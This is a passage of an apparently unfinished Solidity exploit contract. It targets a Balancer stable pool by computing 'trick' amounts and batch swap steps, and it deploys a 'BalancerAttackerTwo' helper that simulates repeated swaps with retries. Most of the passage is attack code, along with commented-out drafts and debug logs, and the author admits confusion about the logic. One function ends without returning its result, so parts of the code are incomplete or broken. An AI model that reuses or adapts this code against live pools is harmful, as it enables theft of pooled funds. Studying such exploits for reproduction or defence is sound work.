            }
            // console.log('AmountOut:', amountOut);

            

            if (amountOut != 1 ) {
                balances[nonTrickIndex] -= amountOut;
                swapsRound1[i*2+1] = IVault.BatchSwapStep({
                poolId: poolId,
                assetInIndex: nonTrickIndex,
                assetOutIndex: bptIndex,
                amount: amountOut,
                userData: ""
            }); 
            }

             

            i++;
        }
        // console.log('Final i:', i);
        for (uint j =0; j< balances.length; j++) {
            console.log('postRound1SwapBalance:', balances[j]);
        }
        // for (uint j =0; j< swapsRound1.length; j++) {
        //     console.log('i: ', j);
        //     console.logBytes32(swapsRound1[j].poolId);
        // }
        IVault.BatchSwapStep[] memory swapsTrimmed = new IVault.BatchSwapStep[]((i-1)*2); // this is ridiculous
        // console.log('Trimmed Length:', swapsTrimmed.length);
        // for (uint256 j = 0; j < swapsTrimmed.length; j++) {
        //     swapsTrimmed[j] = swapsRound1[j];
        // }
        // for (uint i =0; i< swapsTrimmed.length; i++) {
        //     console.log('Trimmed i: ', i);
        //     console.logBytes32(swapsTrimmed[i].poolId);
        // }
        return (swapsTrimmed, balances);

    }

    function generateAmts2(uint256[] memory balances, uint256[] memory sF, uint256 trickIndex, uint256 nonTrickIndex, uint256 trickAmt, uint256 currentAmp, uint256 swapFeePercent, IAsset[] memory assets) internal returns(IVault.BatchSwapStep[] memory) {
        // BalancerAttackerTwo  balancerAttackTwo = new BalancerAttackerTwo(weth); // for now
        
        uint256[] memory newBalances = new uint256[](2);
        newBalances[0] = balances[nonTrickIndex];
        newBalances[1] = balances[trickIndex];
        uint256[] memory sF_new = new uint256[](2);
        sF_new[0] = sF[nonTrickIndex];
        sF_new[1] = sF[trickIndex];
        for (uint i = 0; i < sF_new.length; i++) {
            console.log('sF_new:', sF_new[i]);
        }
        
        IAsset[] memory assets_new = new IAsset[](2);
        assets_new[0] = assets[nonTrickIndex];
        assets_new[1] = assets[trickIndex];

        // uint256 length = 75; // alright I have No clue what the condition is that defines the length / causes a loop exit

        // uint256[] memory swapAmounts = new uint256[](length);

        uint256[] memory swapAmounts = delegate(
            assets_new,
            newBalances,
            sF_new,
            trickAmt,
            currentAmp,
            swapFeePercent
        );
        

        /* Have to go from 1 sF -> >1 sf??? maybe make a simple "playerBalance" variable to keep track of internal balance?
        and investigate this internal balance tracking logic in Balancer
        */
    //    uint256 track;
    }
        // for (uint i = 0; i < length; i++) { 
        //     // console.log('---- i loop ----');
        //     uint256 checkBal = newBalances[0];
        //     uint256 tokenInIndex;
        //     uint256 tokenOutIndex;
        //     uint256 amountOut;
        //     if (checkBal > trickAmt) {
        //         if (checkBal > trickAmt + 1) {
        //             // console.log(' test 1 ');
        //             amountOut = checkBal - trickAmt - 1;
        //         } else {
        //             // console.log(' test 2 ');
        //             amountOut = trickAmt; // or could just be checkBal - 1
        //         }
        //         tokenInIndex = 1;
        //         tokenOutIndex = 0;

        //     } else {
        //         if (checkBal == 1) {
        //             // console.log(' test 3 ');
        //             tokenInIndex = 0;
        //             tokenOutIndex = 1;
        //             // console.log('checkBal:', checkBal);
        //             amountOut = truncateTo2SigDigits(newBalances[1]);
        //             // console.log('amountOut:', amountOut);
        //         } else {
        //             console.log('-- I SCREWED UP ---');
        //             revert();
        //         }
        //     }
        //     // console.log('---- SWAP ----');
        //     // console.log('Iteration:', i);
        //     console.log('PreSwap Balances:', newBalances[0], newBalances[1]);
        //     console.log('TokenInIndex:', tokenInIndex);
        //     console.log('TokenOutIndex:', tokenOutIndex);
        //     console.log('AmountOut:', amountOut);
        //     console.log('checkBal:', checkBal);
        //     // console.log('CurrentAmp:', currentAmp);
        //     // console.log('SwapFeePercent:', swapFeePercent);
        //     try balancerAttackTwo.swapGivenOut(
        //         assets_new,
        //         newBalances,
        //         sF_new,
        //         tokenInIndex,
        //         tokenOutIndex,
        //         amountOut,
        //         currentAmp,
        //         swapFeePercent
        //     ) returns (uint256[] memory result) {
        //         newBalances = result;
        //         swapAmounts[i] = amountOut;
        //     } catch (bytes memory lowLevelData) {
        //         // This will catch revert reasons from `revert("reason")`
        //         console.log("--- REVERT ---");
        //         console.logBytes(lowLevelData);
        //         amountOut = amountOut * 90 / 100; // reduce by 10% and try again
        //         try balancerAttackTwo.swapGivenOut(
        //             assets_new,
        //             newBalances,
        //             sF_new,
        //             tokenInIndex,
        //             tokenOutIndex,
        //             amountOut,
        //             currentAmp,
        //             swapFeePercent
        //         ) returns (uint256[] memory result) {
        //             newBalances = result;
        //             swapAmounts[i] = amountOut;
        //         } catch (bytes memory lowLevelData) {
        //             console.log("--- REVERT AGAIN ---");
        //             console.logBytes(lowLevelData);
        //             amountOut = amountOut * 90 / 100; // reduce by another 10% and try again
        //             try balancerAttackTwo.swapGivenOut( // I think its just this 3? like I don't think its a specific loop or anything
        //                 assets_new,
        //                 newBalances,
        //                 sF_new,
        //                 tokenInIndex,
        //                 tokenOutIndex,
        //                 amountOut,
        //                 currentAmp,
        //                 swapFeePercent
        //             ) returns (uint256[] memory result) {
        //                 newBalances = result;
        //                 swapAmounts[i] = amountOut;
        //             } catch (bytes memory lowLevelData) {
        //                 console.log("--- REVERT YET AGAIN ---");
        //                 console.logBytes(lowLevelData);
        //             }
        //         }
        //     }
        // }
        // console.log('Track: ', track);
    // }

    //stack too deep while testing holy headache - "delegate" is prob a pretty dumb & misleading name
    function delegate(
        IAsset[] memory assets_new,
        uint256[] memory balances,
        uint256[] memory sF_new,
        uint256 trickAmt,
        uint256 currentAmp,
        uint256 swapFeePercent
        ) internal returns (uint256[] memory) {
            console.log('----- DELEGATE FUNCTION -----');
            BalancerAttackerTwo  balancerAttackTwo = new BalancerAttackerTwo(weth);

        // uint256 length = 75;

        // uint256 [] memory swapAmounts = new uint256[](length);

        uint256 track;

        uint256 length = 75;
        uint256[] memory swapAmounts = new uint256[](length);
        

        for (uint i = 0; i < length; i++) {
            (uint256[] memory newBalances, uint256 amountOut, uint256 tempTrack) = _doDelegateSwap(
                balancerAttackTwo,
                assets_new,
                balances,
                sF_new,
                trickAmt,
                currentAmp,
                swapFeePercent,
                track
            );
            balances = newBalances;
            swapAmounts[i] = amountOut;
            track = tempTrack;
        }
    // }
            
        // for (uint i = 0; i < length; i++) { 
        //     // console.log('---- i loop ----');
        //     uint256 checkBal = balances[0];
        //     uint256 tokenInIndex;
        //     uint256 tokenOutIndex;
        //     uint256 amountOut;
        //     if (checkBal > trickAmt) {
        //         if (checkBal > trickAmt + 1) {
        //             // console.log(' test 1 ');
        //             amountOut = checkBal - trickAmt - 1;
        //         } else {
        //             // console.log(' test 2 ');
        //             amountOut = trickAmt; // or could just be checkBal - 1
        //         }
        //         tokenInIndex = 1;
        //         tokenOutIndex = 0;

        //     } else {
        //         if (checkBal == 1) {
        //             // console.log(' test 3 ');
        //             tokenInIndex = 0;
        //             tokenOutIndex = 1;
        //             // console.log('checkBal:', checkBal);
        //             amountOut = truncateTo2SigDigits(balances[1]);
        //             // console.log('amountOut:', amountOut);
        //             // unchecked {
        //             //     track++;
        //             // }
        //         } else {
        //             console.log('-- I SCREWED UP ---');
        //             revert();
        //         }
        //     }
        //     // console.log('---- SWAP ----');
        //     // console.log('Iteration:', i);
        //     console.log('PreSwap Balances:', balances[0], balances[1]);
        //     console.log('TokenInIndex:', tokenInIndex);
        //     console.log('TokenOutIndex:', tokenOutIndex);
        //     console.log('AmountOut:', amountOut);
        //     console.log('checkBal:', checkBal);
        //     // console.log('CurrentAmp:', currentAmp);
        //     // console.log('SwapFeePercent:', swapFeePercent);
        //     try balancerAttackTwo.swapGivenOut(
        //         assets_new,
        //         balances,
        //         sF_new,
        //         tokenInIndex,
        //         tokenOutIndex,
        //         amountOut,
        //         currentAmp,
        //         swapFeePercent
        //     ) returns (uint256[] memory result) {
        //         balances = result;
        //         swapAmounts[i] = amountOut;
        //     } catch (bytes memory lowLevelData) {
        //         // This will catch revert reasons from `revert("reason")`
        //         console.log("--- REVERT ---");
        //         console.logBytes(lowLevelData);
        //         amountOut = amountOut * 90 / 100; // reduce by 10% and try again
        //         try balancerAttackTwo.swapGivenOut(
        //             assets_new,
        //             balances,
        //             sF_new,
        //             tokenInIndex,
        //             tokenOutIndex,
        //             amountOut,
        //             currentAmp,
        //             swapFeePercent
        //         ) returns (uint256[] memory result) {
        //             balances = result;
        //             swapAmounts[i] = amountOut;
        //         } catch (bytes memory lowLevelData) {
        //             console.log("--- REVERT AGAIN ---");
        //             console.logBytes(lowLevelData);
        //             amountOut = amountOut * 90 / 100; // reduce by another 10% and try again
        //             try balancerAttackTwo.swapGivenOut( // I think its just this 3? like I don't think its a specific loop or anything
        //                 assets_new,
        //                 balances,
        //                 sF_new,
        //                 tokenInIndex,
        //                 tokenOutIndex,
        //                 amountOut,
        //                 currentAmp,
        //                 swapFeePercent
        //             ) returns (uint256[] memory result) {
        //                 balances = result;
        //                 swapAmounts[i] = amountOut;
        //             } catch (bytes memory lowLevelData) {
        //                 console.log("--- REVERT YET AGAIN ---");
        //                 console.logBytes(lowLevelData);
        //             }
        //         }
        //     }
        // }
        
        console.log('Track: ', track);

        return swapAmounts;

    }

    function _doDelegateSwap(
    BalancerAttackerTwo balancerAttackTwo,
    IAsset[] memory assets_new,
    uint256[] memory balances,
    uint256[] memory sF_new,
    uint256 trickAmt,
    uint256 currentAmp,
    uint256 swapFeePercent,
    uint256 track
) internal returns (uint256[] memory, uint256, uint256) {
    uint256 checkBal = balances[0];
    uint256 tokenInIndex;
    uint256 tokenOutIndex;
    uint256 amountOut;

    if (checkBal > trickAmt) {
        if (checkBal > trickAmt + 1) {
            amountOut = checkBal - trickAmt - 1;
        } else {
            amountOut = trickAmt;
        }
        tokenInIndex = 1;
        tokenOutIndex = 0;
    } else {
        if (checkBal == 1) {
            tokenInIndex = 0;
            tokenOutIndex = 1;
            amountOut = truncateTo2SigDigits(balances[1]);
            unchecked {
                track++;
            }
        } else {
            console.log('-- I SCREWED UP ---');
            revert();
        }
    }

    try balancerAttackTwo.swapGivenOut(
        assets_new,
        balances,
        sF_new,
        tokenInIndex,
        tokenOutIndex,
        amountOut,
        currentAmp,
        swapFeePercent
    ) returns (uint256[] memory result) {
        
        return (result, amountOut, track);
    } catch (bytes memory lowLevelData) {
        console.log("--- REVERT ---");
        console.logBytes(lowLevelData);
        amountOut = amountOut * 90 / 100;
        try balancerAttackTwo.swapGivenOut(
            assets_new,
            balances,
            sF_new,
            tokenInIndex,
            tokenOutIndex,
            amountOut,
            currentAmp,
            swapFeePercent
        ) returns (uint256[] memory result) {
            return (result, amountOut, track);
        } catch (bytes memory lowLevelData2) {
            console.log("--- REVERT AGAIN ---");
            console.logBytes(lowLevelData2);
            amountOut = amountOut * 90 / 100;
            try balancerAttackTwo.swapGivenOut(
                assets_new,
                balances,
                sF_new,
                tokenInIndex,
                tokenOutIndex,
                amountOut,
                currentAmp,
                swapFeePercent
            ) returns (uint256[] memory result) {
                return (result, amountOut, track);
            } catch (bytes memory lowLevelData3) {
                console.log("--- REVERT YET AGAIN ---");
                console.logBytes(lowLevelData3);
                // return (balances, amountOut);
            }
        }
    }
}

    //Below is incorrect
    //I swear this HAS to be in this contract as well... I dont know why there needed to be a second contract deployed and used for the second round of calcs though.
    // function swapWithBpt(
    //     uint256[] memory balances,
    //     uint256[] memory scalingFactors,
    //     uint256 tokenIn,
    //     uint256 tokenOut,
    //     uint256 amountOut,
    //     uint256 amp,
    //     uint256 fee
    // ) internal returns (uint256[] memory) {
        
    //     _upscaleArray(balances, scalingFactors);
    //     for (uint i = 0; i < balances.length; i++) {
    //         console.log('Upscaled Balance', i, ':', balances[i]);
    //     }        

    //     amountOut = _upscale(
    //         amountOut,
    //         scalingFactors[tokenOut]
    //     );

    //     (
    //         uint256 preJoinExitSupply,
    //         uint256[] memory balances,
    //         uint256 currentAmp,
    //         uint256 preJoinExitInvariant
    //     ) = _beforeJoinExit(balances);

        

    //     return balances;

    // }
    // /**
    //  * @dev Pay any due protocol fees and calculate values necessary for performing the join/exit.
    //  */
    // function _beforeJoinExit(uint256[] memory balances)
    //     internal
    //     returns (
    //         uint256,
    //         uint256[] memory,
    //         uint256,
    //         uint256
    //     )
    // {
    //     // (uint256 lastJoinExitAmp, uint256 lastPostJoinExitInvariant) = getLastJoinExitData();
    //     (uint256 lastJoinExitAmp, uint256 lastPostJoinExitInvariant) = IBalancerPool(pool).getLastJoinExitData();
    //     console.log('lastJoinExitAmp:', lastJoinExitAmp);
    //     console.log('lastPostJoinExitInvariant:', lastPostJoinExitInvariant);
    //     (
    //         uint256 preJoinExitSupply,
    //         uint256[] memory balances,
    //         uint256 oldAmpPreJoinExitInvariant
    //     ) = _payProtocolFeesBeforeJoinExit(registeredBalances, lastJoinExitAmp, lastPostJoinExitInvariant);

    //     // // If the amplification factor is the same as it was during the last join/exit then we can reuse the
    //     // // value calculated using the "old" amplification factor. If not, then we have to calculate this now.
    //     // (uint256 currentAmp, ) = _getAmplificationParameter();
    //     // uint256 preJoinExitInvariant = currentAmp == lastJoinExitAmp
    //     //     ? oldAmpPreJoinExitInvariant
    //     //     : StableMath._calculateInvariant(currentAmp, balances);

    //     // return (preJoinExitSupply, balances, currentAmp, preJoinExitInvariant);
    // }
    //  function _payProtocolFeesBeforeJoinExit(
    //     uint256[] memory balances,
    //     uint256 lastJoinExitAmp,
    //     uint256 lastPostJoinExitInvariant
    //  )
    //     internal
    //     returns (
    //         uint256,
    //         uint256[] memory,
    //         uint256
    //     ) {

    //         balances = _dropBptItem(balances);

    //     }
        


    //  function _addSwapFeeAmount(uint256 amount, uint256 fee) internal view returns (uint256) {
    //     // This returns amount + fee amount, so we round up (favoring a higher fee amount).
    //     return amount.divUp(fee.complement());
    // }
    // function _dropBptItem(uint256[] memory amounts) internal view returns (uint256[] memory) {
    //     uint256[] memory amountsWithoutBpt = new uint256[](amounts.length - 1);
    //     for (uint256 i = 0; i < amountsWithoutBpt.length; i++) {
    //         amountsWithoutBpt[i] = amounts[i < getBptIndex() ? i : i + 1];
    //     }

    //     return amountsWithoutBpt;
    // }

    
}
